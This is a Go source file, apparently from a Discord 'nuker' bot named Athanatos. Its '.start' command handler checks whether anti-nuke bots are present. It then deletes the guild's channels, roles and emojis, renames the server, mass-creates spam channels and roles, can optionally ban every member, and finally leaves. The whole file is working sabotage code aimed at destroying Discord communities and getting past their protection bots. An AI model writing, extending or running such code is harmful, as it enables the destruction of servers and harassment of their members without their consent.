package commands

import (
	"Athanatos/core/bypass"
	"Athanatos/core/creating"
	"Athanatos/core/removing"
	"Athanatos/core/requests"
	"Athanatos/core/start_end"
	"Athanatos/core/utils"
	"fmt"
	"log"
	"os"
	"strconv"
	"sync"

	"github.com/bwmarrin/discordgo"
)

var (
	usedCommands = make(map[string]struct{})

	queue = make(chan string, 100)
	mutex = &sync.Mutex{}

	botList  = []string{"Security", "Wick"}
	CountBot int
)

func Start(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}

	OWNER_ID := os.Getenv("BOT_OWNER_ID")
	MASS_BAN := os.Getenv("MASS_BAN")
	MASSBAN, _ := strconv.ParseBool(MASS_BAN)
	NON_OWNERS_CAN_NUKE := os.Getenv("NON_OWNERS_CAN_NUKE")
	NON_OWNERS_CAN_NUKE_BOOL, _ := strconv.ParseBool(NON_OWNERS_CAN_NUKE)

	CHANNELS_SPAM_CT, err := strconv.Atoi(os.Getenv("CHANNELS_SPAM_CT"))

	if err != nil {
		CHANNELS_SPAM_CT = 50
	}
	CHANNELS_SPAM_CT = utils.Clamp(CHANNELS_SPAM_CT)

	ROLES_SPAM_CT, err := strconv.Atoi(os.Getenv("ROLES_SPAM_CT"))

	if err != nil {
		ROLES_SPAM_CT = 50
	}
	ROLES_SPAM_CT = utils.Clamp(ROLES_SPAM_CT)

	if m.Content == ".start" {
		if m.Author.ID != OWNER_ID && !NON_OWNERS_CAN_NUKE_BOOL {
			fmt.Println("Non-owner attempted to use the bot: ", m.Author.ID)
			err := s.ChannelMessageDelete(m.ChannelID, m.ID)
			if err != nil {
				log.Println("Failed to delete message:", err)
			} else {
				s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
			}
			return
		}
		mutex.Lock()
		_, alreadyUsed := usedCommands[m.GuildID]
		if alreadyUsed {
			mutex.Unlock()
			s.ChannelMessageSend(
				m.ChannelID,
				"# Error!\n**The .start command has already been used on this server.**",
			)
			return
		}

		usedCommands[m.GuildID] = struct{}{}
		mutex.Unlock()

		queue <- m.GuildID
		requests.HandleQueue(s)

		s.ChannelMessageDelete(m.ChannelID, m.ID)

		mutex.Lock()
		defer mutex.Unlock()

		botNicknames, err := bypass.GetBotNicks(s, m.GuildID)
		if err != nil {
			log.Fatal(err)
		}

		for _, nickname := range botNicknames {
			for _, botID := range botList {
				if nickname == botID {
					fmt.Println("Found ", nickname)
					CountBot++
				}
			}
		}

		if CountBot == 0 {
			fmt.Println("There are no antinuke bots.")
		} else {
			fmt.Println("There are", CountBot, "antinuke bot(s).")
			CountBot = 0
		}

		fmt.Println("Nuking...")

		start_end.Logs(s, m)

		wg.Add(1)
		go func() {
			defer wg.Done()
			channels, _ := s.GuildChannels(m.GuildID)
			creating.DeleteChannels(s, channels)
		}()
		wg.Wait()

		creating.GuildRename(s, m)
		bypass.PhoneLock(m)

		start_end.InviteCreate(s, m)

		user, _ := s.User("@me")

		for i := 0; i < CHANNELS_SPAM_CT; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				creating.TextSpam(s, m, wg, user.Username, discordgo.EndpointUserAvatar(user.ID, user.Avatar))
			}()
		}
		wg.Wait()

		wg.Add(1)
		go func() {
			defer wg.Done()
			creating.DeleteRoles(s, m)
		}()
		wg.Wait()

		wg.Add(1)
		go func() {
			defer wg.Done()
			removing.EmojiDelete(s, m)
		}()
		wg.Wait()

		creating.EditRoles(s, m)

		for i := 0; i < ROLES_SPAM_CT; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				creating.RolesSpam(s, m)
			}()
		}
		wg.Wait()

		if MASSBAN {
			wg.Add(1)
			go func() {
				defer wg.Done()
				removing.MemberBan(s, m)
			}()
			wg.Wait()
		} else {
			fmt.Println("MASS_BAN is disabled, no mass ban initiated.")
		}

		start_end.Leave(s, m)

	} else {
		return
	}

}
